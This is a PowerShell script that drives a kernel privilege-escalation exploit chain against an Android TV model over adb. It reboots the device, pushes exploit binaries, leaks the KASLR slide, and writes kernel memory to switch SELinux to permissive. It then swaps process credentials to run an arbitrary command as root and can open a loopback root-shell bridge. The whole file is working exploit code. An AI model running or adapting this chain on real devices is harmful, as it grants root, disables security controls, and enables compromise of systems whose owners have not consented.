[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)][string]$Command,
    [string]$Adb = $env:ADB,
    [switch]$NoReboot,
    [int]$BootTimeoutSec = 120
)

# PH1M_EA_9970A temporary-root orchestrator (offline-built GhostLock port).
# Default: reboot to a clean boot, exploit fresh KASLR, disable SELinux, swap cred,
# run the requested command as a normalized root child, keep the root holder alive.
# Does not flash or write any partition.
$ErrorActionPreference = 'Stop'
$Project = Split-Path -Parent $MyInvocation.MyCommand.Path
$MsgName = Join-Path $Project 'bin\gl_ph1m_msgname'
$CredBin = Join-Path $Project 'bin\gl_ph1m_cred'
$RemoteMsg = '/data/local/tmp/gl_ph1m_msgname'
$RemoteCred = '/data/local/tmp/gl_ph1m_cred'

if (-not $Adb) {
    $cmd = Get-Command adb -ErrorAction SilentlyContinue
    if ($cmd) { $Adb = $cmd.Source }
    elseif (Test-Path 'C:\Program Files\Unity\Hub\Editor\6000.3.27f1\Editor\Data\PlaybackEngines\AndroidPlayer\SDK\platform-tools\adb.exe') {
        $Adb = 'C:\Program Files\Unity\Hub\Editor\6000.3.27f1\Editor\Data\PlaybackEngines\AndroidPlayer\SDK\platform-tools\adb.exe'
    } else { throw 'adb not found. Set $env:ADB or pass -Adb.' }
}
if (-not (Test-Path -LiteralPath $MsgName)) { throw "Missing binary: $MsgName" }
if (-not (Test-Path -LiteralPath $CredBin)) { throw "Missing binary: $CredBin" }

function Invoke-Adb {
    param([Parameter(ValueFromRemainingArguments = $true)][string[]]$Args)
    $out = & $Adb @Args 2>&1
    if ($LASTEXITCODE -ne 0) { throw "adb $($Args -join ' ') failed: $($out -join ' ')" }
    return ($out | ForEach-Object { "$_" })
}
function Get-ShText([string]$RemoteCommand) {
    $r = & $Adb shell $RemoteCommand 2>&1
    return (($r | ForEach-Object { "$_" }) -join "`n").Trim()
}
function Test-Online {
    $d = & $Adb devices 2>$null
    return [bool]($d | Select-String '^\S+\s+device($|\s)')
}
function Wait-Boot {
    $deadline = (Get-Date).AddSeconds($BootTimeoutSec)
    Start-Sleep -Seconds 4
    while ((Get-Date) -lt $deadline) {
        if (Test-Online) {
            try {
                $boot = Get-ShText 'getprop sys.boot_completed'
                if ($boot -eq '1') { Start-Sleep -Seconds 4; return }
            } catch {}
        }
        Start-Sleep -Seconds 2
    }
    throw 'TV did not return to Android within timeout'
}

# Fresh slots usable for one plain-owner write each on a single boot.
# All stay below the bm_pmd page boundary for fake task pi_lock at slot+0x814.
$FreshSlots = @(0x40, 0xc0, 0x100, 0x140, 0x240, 0x340, 0x440, 0x540,
                0x640, 0x680, 0x6c0, 0x700, 0x740, 0x780)
$slotIndex = 0
function Next-Slot {
    if ($slotIndex -ge $FreshSlots.Count) { throw 'No fresh slots left on this boot' }
    $s = $FreshSlots[$slotIndex]
    $script:slotIndex++
    return $s
}

if (-not $NoReboot) {
    Write-Host '[*] Rebooting TV to a clean boot...'
    try { & $Adb reboot 2>$null | Out-Null } catch {}
    Wait-Boot
}

$bootId = Get-ShText 'cat /proc/sys/kernel/random/boot_id'
$uptime = (Get-ShText 'cut -d. -f1 /proc/uptime')
$enforce = Get-ShText 'getenforce'
$perf = Get-ShText 'cat /proc/sys/kernel/perf_event_paranoid'
Write-Host "[*] boot_id=$bootId uptime=${uptime}s selinux=$enforce perf_event_paranoid=$perf"
if ($perf -ne '-1') { throw "perf_event_paranoid=$perf (expected -1 on clean boot). Reboot with this script without -NoReboot." }
if ($enforce -ne 'Enforcing') { throw "Expected clean Enforcing boot, got $enforce. Reboot without -NoReboot." }

Write-Host '[*] Pushing binaries...'
& $Adb push $MsgName $RemoteMsg 2>&1 | Out-Null
& $Adb push $CredBin $RemoteCred 2>&1 | Out-Null
[void](Invoke-Adb shell 'chmod 755 /data/local/tmp/gl_ph1m_msgname /data/local/tmp/gl_ph1m_cred; rm -f /data/local/tmp/gl_ph1m_*.log /data/local/tmp/gl_final_leak.log')

# ---- 1) KASLR slide from read-only perf leak ----
$slide = $null
for ($try = 1; $try -le 3 -and -not $slide; $try++) {
    $raw = Get-ShText 'timeout 35 /data/local/tmp/gl_ph1m_msgname leak > /data/local/tmp/gl_final_leak.log 2>&1; cat /data/local/tmp/gl_final_leak.log'
    $m = [regex]::Match($raw, 'slide = 0x([0-9a-fA-F]+)')
    if ($m.Success) { $slide = [Convert]::ToUInt64($m.Groups[1].Value, 16) }
    if (-not $slide) { Write-Host "[!] leak attempt $try failed"; Start-Sleep -Seconds 1 }
}
if (-not $slide) { throw 'KASLR leak failed; TV untouched' }
Write-Host ('[*] slide=0x{0:x}' -f $slide)

# ---- 2) Disable SELinux by writing zero low byte to selinux_state+1 ----
$LinkSelinuxState = [Convert]::ToUInt64('ffffff800940b468', 16)
$LinkBmPmd800 = [Convert]::ToUInt64('ffffff80093cf800', 16)
$selTarget = $LinkSelinuxState + $slide + 1
$selValue = $LinkBmPmd800 + $slide
$selOk = $false
while (-not $selOk) {
    $slot = Next-Slot
    $hexSlot = '{0:x}' -f $slot
    $log = "/data/local/tmp/gl_ph1m_selinux_$hexSlot.log"
    $remote = "cd /data/local/tmp; rm -f $log; nohup ./gl_ph1m_cred write64 0x$('{0:x}' -f $selTarget) 0x$('{0:x}' -f $selValue) 0x$hexSlot > $log 2>&1 &"
    [void](Invoke-Adb shell $remote)
    Write-Host "[*] SELinux write attempt slot=0x$hexSlot target=0x$('{0:x}' -f $selTarget) value=0x$('{0:x}' -f $selValue)"
    $deadline = (Get-Date).AddSeconds(12)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Milliseconds 400
        if (-not (Test-Online)) { throw 'TV went offline during SELinux phase (reboot/crash). Re-run script.' }
        $en = Get-ShText 'getenforce'
        if ($en -eq 'Permissive') { $selOk = $true; break }
        if ($en -eq 'Disabled') { $selOk = $true; break }
        $lg = Get-ShText "grep -a 'post-walk' $log 2>/dev/null; true"
        if ($lg -match 'post-walk') { break }
    }
    if ($selOk) { Write-Host "[+] SELinux is Permissive after slot=0x$hexSlot" }
    else { throw "plain-owner miss at SELinux slot=0x$hexSlot on this clean boot; request fresh boot" }
}

# ---- 3) Cred swap + arbitrary command via normalized root child ----
$bridgePort = 0
$bridgeMatch = [regex]::Match($Command, '^--bridge(?::|\s+)(\d+)$')
if ($bridgeMatch.Success) { $bridgePort = [int]$bridgeMatch.Groups[1].Value }
$escaped = $Command.Replace("'", "'\''")
$rootOk = $false
$holderPid = $null
while (-not $rootOk) {
    $slot = Next-Slot
    $hexSlot = '{0:x}' -f $slot
    $logName = "gl_ph1m_root_$hexSlot.log"
    $log = "/data/local/tmp/$logName"
    if ($bridgePort -gt 0) {
        $remote = "cd /data/local/tmp; rm -f $log; nohup ./gl_ph1m_cred bridge $bridgePort 0x$hexSlot > $log 2>&1 &"
    } else {
        $remote = "cd /data/local/tmp; rm -f $log; nohup ./gl_ph1m_cred run '$escaped' 0x$hexSlot > $log 2>&1 &"
    }
    [void](Invoke-Adb shell $remote)
    if ($bridgePort -gt 0) { Write-Host "[*] cred swap attempt slot=0x$hexSlot; launching loopback root-shell bridge on port $bridgePort" }
    else { Write-Host "[*] cred swap attempt slot=0x$hexSlot; command: $Command" }
    $deadline = (Get-Date).AddSeconds(28)
    while ((Get-Date) -lt $deadline) {
        Start-Sleep -Milliseconds 700
        if (-not (Test-Online)) { throw 'TV went offline during cred phase (reboot/crash). Re-run script.' }
        $tail = Get-ShText "cat $log 2>/dev/null"
        if ($tail -match '\[PH1M\] PARENT HOLD: cred=') { $rootOk = $true; break }
        if ($tail -match '\*\*\* NOT ROOT \*\*\*|LEAK FAILED|KASLR') { break }
    }
    if ($rootOk) {
        if ($bridgePort -gt 0) {
            $ready = $false
            for ($b = 0; $b -lt 20 -and -not $ready; $b++) {
                Start-Sleep -Milliseconds 500
                $now = Get-ShText "cat $log 2>/dev/null"
                if ($now -match '\[PH1M\] BRIDGE READY') { $ready = $true; break }
                if ($now -match '\[PH1M\] BRIDGE (bind|listen|socket|exec) failed') { throw 'Bridge server failed to start; see device log' }
            }
            if (-not $ready) { throw 'Bridge server did not report READY; see device log' }
        }
        $info = Get-ShText "grep -aE '^\[PH1M\]|\*\*\* NOT ROOT|CRED SWAP|normalized proof child|PARENT HOLD|uid=|^Cap|^Permissive$|^Enforcing$' $log 2>/dev/null"
        Write-Host '================ ROOT COMMAND OUTPUT (from device log) ================'
        $lines = Get-ShText "cat $log 2>/dev/null"
        foreach ($line in ($lines -split "`n")) {
            if ($line -notmatch '^\[v82\]|^\[\*\] (perf base|image_base|slide|fake_lock|diag|trace_marker|enforce before|round|ring|requeue|post-requeue|walk|post-walk|probe_done)|^\[!\] leak|^\[v85\]') {
                Write-Host $line
            }
        }
        Write-Host '======================================================================'
        # Identify the cred holder by its threads: holder has waiter/owner
        # helper threads (>=2); the outer parent and bridge server have one.
        $hp = Get-ShText 'for p in $(pgrep gl_ph1m_cred); do t=$(ls /proc/$p/task 2>/dev/null | wc -l); [ "$t" -ge 2 ] && echo "$p $t"; done'
        foreach ($hline in ($hp -split "`n")) {
            if ($hline.Trim() -match '^(\d+)\s+\d+$') { $holderPid = $Matches[1]; break }
        }
        if (-not $holderPid) {
            # Fallback: outer parent prints "[*] … pid=<holder>" after its sleep.
            for ($w = 0; $w -lt 35 -and -not $holderPid; $w++) {
                Start-Sleep -Seconds 1
                $nowLines = Get-ShText "cat $log 2>/dev/null"
                $m = [regex]::Match($nowLines, '(?m)^\[\*\] [^\r\n]*pid=(\d+)')
                if ($m.Success) { $holderPid = $m.Groups[1].Value }
            }
        }
        Write-Host "[+] Root holder pid=$holderPid device_log=$log"
        Write-Host '[+] Do NOT kill the holder; reboot restores clean state.'
    } else {
        throw "plain-owner miss at cred slot=0x$hexSlot on this clean boot; request fresh boot"
    }
}

Write-Host "[+] DONE boot_id=$bootId slide=0x$('{0:x}' -f $slide) holder_pid=$holderPid"
